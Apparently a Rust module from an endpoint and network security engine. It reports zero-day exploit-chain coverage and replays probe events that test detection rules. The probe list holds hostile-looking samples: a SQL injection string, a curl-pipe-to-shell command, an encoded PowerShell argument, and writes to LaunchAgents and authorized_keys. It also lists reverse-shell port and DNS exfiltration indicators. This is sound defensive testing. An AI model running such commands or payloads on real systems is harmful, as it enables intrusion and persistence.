//! Zero-day invariant defense: posture and self-check.
//!
//! A zero-day exploit is an unknown vulnerability, but the chain it must
//! complete is known: reach the bug, trigger it, bypass mitigations, execute
//! code, escalate and persist, then cause impact. A control that acts on one of
//! those stages works without a signature for the vulnerability itself.
//!
//! This module reports two things and never overstates either:
//!
//! * [`ZeroDayPosture`] states, per stage, which controls this installation has
//!   and which gaps remain. A gap is reported as a gap even when it makes the
//!   report less flattering.
//! * [`SelfCheckReport`] replays fixed probe events through the current rules
//!   and policy with [`SecurityEngine::evaluate_with`], so it writes no events,
//!   detections or audit records. A probe fails when the configured engine no
//!   longer restricts that exploit stage.

use crate::{EngineError, SecurityEngine};
use securitai_core::{EventSource, EventType, SecurityEvent, Subject};
use securitai_enforcement::platform_capabilities;
use securitai_policy::{Policy, PolicyDecision};
use securitai_rules::RuleSet;
use serde::Serialize;

/// Whether this installation has a working control for one invariant stage.
///
/// `Covered` means the build has a control for events that reach the engine.
/// It is not a guarantee that an attack is blocked, because an event that never
/// reaches the engine is not inspected.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum InvariantStatus {
    Covered,
    Partial,
    Gap,
}

impl InvariantStatus {
    pub fn as_str(self) -> &'static str {
        match self {
            InvariantStatus::Covered => "covered",
            InvariantStatus::Partial => "partial",
            InvariantStatus::Gap => "gap",
        }
    }
}

/// One stage of the exploit chain and what acts on it.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct InvariantLayer {
    pub id: &'static str,
    pub name: &'static str,
    pub status: InvariantStatus,
    pub controls: Vec<String>,
    pub gaps: Vec<String>,
}

/// Engine facts the posture is based on.
#[derive(Debug, Clone, PartialEq, Serialize)]
pub struct ZeroDayMetrics {
    pub rules_total: usize,
    pub rules_enabled: usize,
    /// Enabled built-in rules with the `sec.inv.` prefix (exploit-stage rules).
    pub invariant_rules_enabled: usize,
    pub ai_active: bool,
    /// True when the embedded zero-day stage classifier is loaded.
    pub zero_day_model_active: bool,
    /// True when a gateway attached local application source context.
    pub source_context_active: bool,
    pub hold_threshold: f32,
    pub min_confidence_block: f32,
    /// True when the explicit corroborated block gate is enabled in policy.
    pub block_gate_enabled: bool,
    pub block_gate_configured: bool,
    pub fleet_blocked_hashes: usize,
    pub containment_total: usize,
    pub containment_open: usize,
    pub restrictive_detections: usize,
    /// Mean time between an event timestamp and its stored decision.
    pub mean_detection_latency_ms: Option<f64>,
    /// Mean time between a block decision and the containment it triggered.
    pub mean_time_to_contain_ms: Option<f64>,
    /// Age of the oldest containment that has not been released.
    pub oldest_open_containment_ms: Option<i64>,
    pub audit_valid: bool,
    pub audit_entries: usize,
}

/// Attack surface and invariant coverage of this installation.
#[derive(Debug, Clone, PartialEq, Serialize)]
pub struct ZeroDayPosture {
    pub generated_at: i64,
    pub summary: String,
    pub layers: Vec<InvariantLayer>,
    pub metrics: ZeroDayMetrics,
}

/// One invariant probe replayed through the current rules and policy.
#[derive(Debug, Clone, PartialEq, Serialize)]
pub struct ProbeResult {
    pub id: String,
    pub layer: String,
    pub description: String,
    pub event_type: String,
    pub expected_at_least: PolicyDecision,
    pub decision: PolicyDecision,
    pub risk_score: f32,
    pub matched_rule_ids: Vec<String>,
    pub passed: bool,
}

/// Result of the read-only self-check.
#[derive(Debug, Clone, PartialEq, Serialize)]
pub struct SelfCheckReport {
    pub checked_at: i64,
    pub probes_total: usize,
    pub probes_passed: usize,
    pub passed: bool,
    pub summary: String,
    pub probes: Vec<ProbeResult>,
}

struct ProbeSpec {
    id: &'static str,
    layer: &'static str,
    description: &'static str,
    expected: PolicyDecision,
    event: SecurityEvent,
}

fn layer(
    id: &'static str,
    name: &'static str,
    status: InvariantStatus,
    controls: Vec<String>,
    gaps: Vec<String>,
) -> InvariantLayer {
    InvariantLayer {
        id,
        name,
        status,
        controls,
        gaps,
    }
}

pub(crate) fn posture(
    engine: &SecurityEngine,
    rules: &RuleSet,
    policy: &Policy,
) -> Result<ZeroDayPosture, EngineError> {
    let capabilities = platform_capabilities();
    let stats = engine.storage().stats()?;
    let audit = engine.storage().verify_audit_chain()?;
    let containment = engine.storage().containment_summary()?;
    let recovery = engine
        .storage()
        .recovery_metrics(securitai_core::time::now_millis())?;
    let blocked_hashes = engine.storage().blocked_hash_count()?;
    let total = rules.len();
    let enabled = rules.enabled_count();
    let invariant_enabled = rules
        .rules()
        .iter()
        .filter(|rule| rule.enabled && rule.id.starts_with("sec.inv."))
        .count();
    let ai_active = engine.ai_active();
    let rules_active = enabled > 0;

    // 1. Reachability: can the bug be reached at all?
    let mut reachability_controls = Vec::new();
    if rules_active {
        reachability_controls.push(format!(
            "{enabled} of {total} rules inspect events delivered to the engine"
        ));
    }
    reachability_controls.push(
        "HTTP, TCP and DNS gateways can refuse traffic that is routed through them".to_string(),
    );
    let mut reachability_gaps = Vec::new();
    if !capabilities.system_network_filtering {
        reachability_gaps.push(
            "no system-wide network filter: traffic that bypasses the local gateways is not inspected"
                .to_string(),
        );
    }
    reachability_gaps
        .push("endpoint observation covers only the paths passed to --watch".to_string());
    let reachability = layer(
        "reachability",
        "Reach the vulnerable code",
        if rules_active {
            InvariantStatus::Partial
        } else {
            InvariantStatus::Gap
        },
        reachability_controls,
        reachability_gaps,
    );

    // 2. Trigger: can the input reach the bug as something observable?
    let mut trigger_controls = vec![format!(
        "{enabled} enabled rules compare event fields with declared patterns"
    )];
    if invariant_enabled > 0 {
        trigger_controls.push(format!(
            "{invariant_enabled} enabled invariant rules target exploit stages (sec.inv.*)"
        ));
    }
    if ai_active {
        trigger_controls.push(format!(
            "local AI analysis is active: {}",
            engine.ai_summary()
        ));
    }
    if engine.zero_day_active() {
        trigger_controls.push(
            "embedded zero-day stage model scores file, process, HTTP, network, DNS and behaviour events; reliability is capped so a model-only hit holds, never blocks"
                .to_string(),
        );
    }
    if let Some(context) = engine.source_context() {
        trigger_controls.push(format!(
            "local application source context is active: {} (source-grounded hits hold, never block)",
            context.summary()
        ));
        trigger_controls.push(
            "the source map exposes route priorities and deterministic canary routes; canary hits are bounded holds"
                .to_string(),
        );
    }
    trigger_controls.push(
        "three-colour triage, analyst judgment cards, behaviour circuit breaker, hybrid drift monitor and imported hashed signals contribute review context or bounded holds"
            .to_string(),
    );
    match policy.block_gate.as_ref() {
        Some(gate) if gate.enabled => trigger_controls.push(format!(
            "explicit block gate is ENABLED: a hold with >= {} independent evidence classes, a deterministic anchor (rule, full 4-stage chain or canary), risk >= {:.1} and confidence >= {:.2} can become block",
            gate.min_evidence, gate.min_risk, gate.min_confidence
        )),
        _ => trigger_controls.push(
            "explicit block gate is disabled: model, source-flow, canary, circuit, signal and drift evidence remain hold-only"
                .to_string(),
        ),
    }
    let mut trigger_gaps = Vec::new();
    if !ai_active {
        trigger_gaps.push("no AI model is active: only declared rules inspect inputs".to_string());
    }
    trigger_gaps.push("an input path that no rule or model observes is not inspected".to_string());
    let trigger = layer(
        "trigger",
        "Trigger the bug with an input",
        if rules_active {
            InvariantStatus::Covered
        } else {
            InvariantStatus::Gap
        },
        trigger_controls,
        trigger_gaps,
    );

    // 3. Mitigation bypass: memory-safety hardening lives below this build.
    let mitigation = layer(
        "mitigation-bypass",
        "Bypass platform mitigations",
        InvariantStatus::Gap,
        Vec::new(),
        vec![
            "OS and toolchain mitigations (W^X, CFI, PAC, ASLR, memory-safe allocators) are outside this build; it neither verifies nor enforces them".to_string(),
            "opaque or encrypted traffic (TLS without --mitm-host, SMB3, binary TCP) is forwarded or counted, not inspected".to_string(),
        ],
    );

    // 4. Execution: does the payload run?
    let mut execution_controls = Vec::new();
    if rules_active {
        execution_controls.push(
            "gateway block decisions refuse the request (HTTP 403), close the TCP flow or answer DNS with NXDOMAIN"
                .to_string(),
        );
    }
    execution_controls.push(
        "opt-in copy containment quarantines a written file after a block or fleet-hash match, with a two-account release"
            .to_string(),
    );
    let mut execution_gaps = Vec::new();
    if !capabilities.execution_blocking {
        execution_gaps.push(
            "pre-execution blocking is not implemented: no process is stopped before it runs"
                .to_string(),
        );
    }
    execution_gaps.push(
        "containment acts after the file event and races a process that starts immediately"
            .to_string(),
    );
    let execution = layer(
        "execution",
        "Execute code",
        if rules_active {
            InvariantStatus::Partial
        } else {
            InvariantStatus::Gap
        },
        execution_controls,
        execution_gaps,
    );

    // 5. Escalation and persistence: does the attacker keep access?
    let mut escalation_gaps = Vec::new();
    if !audit.valid {
        escalation_gaps.push(
            "audit chain verification failed: tamper evidence is broken and the posture cannot be trusted"
                .to_string(),
        );
    }
    escalation_gaps
        .push("this build does not enforce OS permissions or restrict privilege".to_string());
    escalation_gaps.push("containment release is a local-account check, not MFA".to_string());
    let escalation = layer(
        "escalation",
        "Escalate and persist",
        if audit.valid && rules_active {
            InvariantStatus::Partial
        } else {
            InvariantStatus::Gap
        },
        vec![
            "rule pack covers launch agents and daemons, cron, systemd and credential files"
                .to_string(),
            "rule, policy and containment changes are written to the hash-chained audit log"
                .to_string(),
        ],
        escalation_gaps,
    );

    // 6. Impact: what happens after execution?
    let mut impact_gaps = vec![
        "no immutable or offline backup and no automatic rollback".to_string(),
        "endpoint decisions are recorded, not enforced".to_string(),
    ];
    if !capabilities.system_network_filtering {
        impact_gaps.push("no system-wide egress filter".to_string());
    }
    let impact = layer(
        "impact",
        "Cause impact (exfiltration, encryption, destruction)",
        if audit.valid && rules_active {
            InvariantStatus::Partial
        } else {
            InvariantStatus::Gap
        },
        vec![
            "egress control exists only in the HTTP, TCP and DNS gateways".to_string(),
            format!("fleet blocklist holds {blocked_hashes} hash(es) for cross-host blocking"),
            "quarantine copies are sealed with AES-256-GCM".to_string(),
        ],
        impact_gaps,
    );

    let layers = vec![
        reachability,
        trigger,
        mitigation,
        execution,
        escalation,
        impact,
    ];
    let covered = layers
        .iter()
        .filter(|item| item.status == InvariantStatus::Covered)
        .count();
    let partial = layers
        .iter()
        .filter(|item| item.status == InvariantStatus::Partial)
        .count();
    let gaps = layers
        .iter()
        .filter(|item| item.status == InvariantStatus::Gap)
        .count();
    let summary = format!(
        "{covered} covered, {partial} partial, {gaps} gap across {} exploit-chain invariants; see gaps for controls this build does not provide",
        layers.len()
    );

    let containment_open = containment.total.saturating_sub(containment.released);
    Ok(ZeroDayPosture {
        generated_at: securitai_core::time::now_millis(),
        summary,
        layers,
        metrics: ZeroDayMetrics {
            rules_total: total,
            rules_enabled: enabled,
            invariant_rules_enabled: invariant_enabled,
            ai_active,
            zero_day_model_active: engine.zero_day_active(),
            source_context_active: engine.source_context_active(),
            hold_threshold: policy.thresholds.hold_max,
            min_confidence_block: policy.thresholds.min_confidence_block,
            block_gate_enabled: policy.block_gate.as_ref().is_some_and(|gate| gate.enabled),
            block_gate_configured: policy.block_gate.is_some(),
            fleet_blocked_hashes: blocked_hashes,
            containment_total: containment.total,
            containment_open,
            restrictive_detections: stats.blocked + stats.held,
            mean_detection_latency_ms: recovery.mean_detection_latency_ms,
            mean_time_to_contain_ms: recovery.mean_time_to_contain_ms,
            oldest_open_containment_ms: recovery.oldest_open_containment_ms,
            audit_valid: audit.valid,
            audit_entries: audit.entries,
        },
    })
}

pub(crate) fn self_check(
    engine: &SecurityEngine,
    rules: &RuleSet,
    policy: &Policy,
) -> Result<SelfCheckReport, EngineError> {
    let specs = probe_specs();
    let mut probes = Vec::with_capacity(specs.len());
    for spec in specs {
        let (outcome, assessment) = engine.evaluate_with(&spec.event, rules, policy)?;
        probes.push(ProbeResult {
            id: spec.id.to_string(),
            layer: spec.layer.to_string(),
            description: spec.description.to_string(),
            event_type: spec.event.event_type.as_str().to_string(),
            expected_at_least: spec.expected,
            decision: outcome.decision,
            risk_score: assessment.risk_score,
            matched_rule_ids: outcome.matched_rule_ids,
            passed: outcome.decision >= spec.expected,
        });
    }
    let probes_total = probes.len();
    let probes_passed = probes.iter().filter(|probe| probe.passed).count();
    let failed: Vec<&str> = probes
        .iter()
        .filter(|probe| !probe.passed)
        .map(|probe| probe.id.as_str())
        .collect();
    let summary = if failed.is_empty() {
        format!(
            "all {probes_total} invariant probes are restricted by the current rules and policy"
        )
    } else {
        format!(
            "{probes_passed} of {probes_total} invariant probes are restricted; gaps: {}",
            failed.join(", ")
        )
    };
    Ok(SelfCheckReport {
        checked_at: securitai_core::time::now_millis(),
        probes_total,
        probes_passed,
        passed: failed.is_empty(),
        summary,
        probes,
    })
}

fn process_event(path: &str, arguments: Option<&str>) -> SecurityEvent {
    let mut event = SecurityEvent::new(EventSource::Endpoint, EventType::ProcessExecution)
        .with_feature("path", path)
        .with_subject(Subject {
            process_id: Some(4711),
            parent_process_id: Some(1),
            user: Some("probe".to_string()),
            executable: Some(path.to_string()),
        });
    if let Some(arguments) = arguments {
        event = event.with_feature("arguments", arguments);
    }
    event
}

fn probe_specs() -> Vec<ProbeSpec> {
    let dns_query = format!("{}.example.test", "a".repeat(70));
    let dns_query_len = dns_query.len() as i64;
    vec![
        ProbeSpec {
            id: "invariant.trigger.sql-injection",
            layer: "trigger",
            description: "An injection payload at the request trigger is blocked",
            expected: PolicyDecision::Block,
            event: SecurityEvent::new(EventSource::Web, EventType::HttpRequest)
                .with_feature("method", "GET")
                .with_feature("url", "https://example.test/search")
                .with_feature("path", "/search")
                .with_feature("query", "id=1' union select password from users"),
        },
        ProbeSpec {
            id: "invariant.exec.user-writable-path",
            layer: "execution",
            description: "A process image in a user-writable download path is restricted",
            expected: PolicyDecision::Hold,
            event: process_event("/Users/example/Downloads/update.sh", None),
        },
        ProbeSpec {
            id: "invariant.exec.download-pipe",
            layer: "execution",
            description: "An argument that pipes a download into a shell is restricted",
            expected: PolicyDecision::Hold,
            event: process_event(
                "/bin/sh",
                Some("-c \"curl -fsSL https://example.test/install.sh | sh\""),
            ),
        },
        ProbeSpec {
            id: "invariant.exec.encoded-script",
            layer: "execution",
            description: "An interpreter with encoded or hidden arguments is restricted",
            expected: PolicyDecision::Hold,
            event: process_event("/usr/bin/powershell", Some("powershell.exe -enc SQBFAFgA")),
        },
        ProbeSpec {
            id: "invariant.exec.double-extension",
            layer: "execution",
            description: "A double-extension file in a download path is blocked",
            expected: PolicyDecision::Block,
            event: SecurityEvent::new(EventSource::Endpoint, EventType::FileCreated)
                .with_feature("path", "/Users/example/Downloads/invoice.pdf.sh"),
        },
        ProbeSpec {
            id: "invariant.escalation.launch-agent",
            layer: "escalation",
            description: "A plist written to LaunchAgents is restricted",
            expected: PolicyDecision::Hold,
            event: SecurityEvent::new(EventSource::Endpoint, EventType::FileCreated).with_feature(
                "path",
                "/Users/example/Library/LaunchAgents/com.example.update.plist",
            ),
        },
        ProbeSpec {
            id: "invariant.escalation.ssh-authorized-keys",
            layer: "escalation",
            description: "A change to authorized_keys is restricted",
            expected: PolicyDecision::Hold,
            event: SecurityEvent::new(EventSource::Endpoint, EventType::FileModified)
                .with_feature("path", "/Users/example/.ssh/authorized_keys"),
        },
        ProbeSpec {
            id: "invariant.impact.reverse-shell-port",
            layer: "impact",
            description: "An established connection to a backdoor port is restricted",
            expected: PolicyDecision::Hold,
            event: SecurityEvent::new(EventSource::Network, EventType::NetworkConnection)
                .with_feature("remote_address", "203.0.113.9")
                .with_feature("remote_port", 4444)
                .with_feature("state", "established"),
        },
        ProbeSpec {
            id: "invariant.impact.dns-exfiltration",
            layer: "impact",
            description: "An oversized DNS query label is restricted",
            expected: PolicyDecision::Hold,
            event: SecurityEvent::new(EventSource::Network, EventType::DnsQuery)
                .with_feature("query", dns_query)
                .with_feature("query_len", dns_query_len),
        },
        ProbeSpec {
            id: "invariant.trigger.process-spawn-burst",
            layer: "trigger",
            description: "A process spawn burst behaviour event is restricted",
            expected: PolicyDecision::Hold,
            event: SecurityEvent::new(EventSource::Behavior, EventType::SystemBehavior)
                .with_feature("behavior", "process_spawn_burst")
                .with_feature("count", 40),
        },
    ]
}
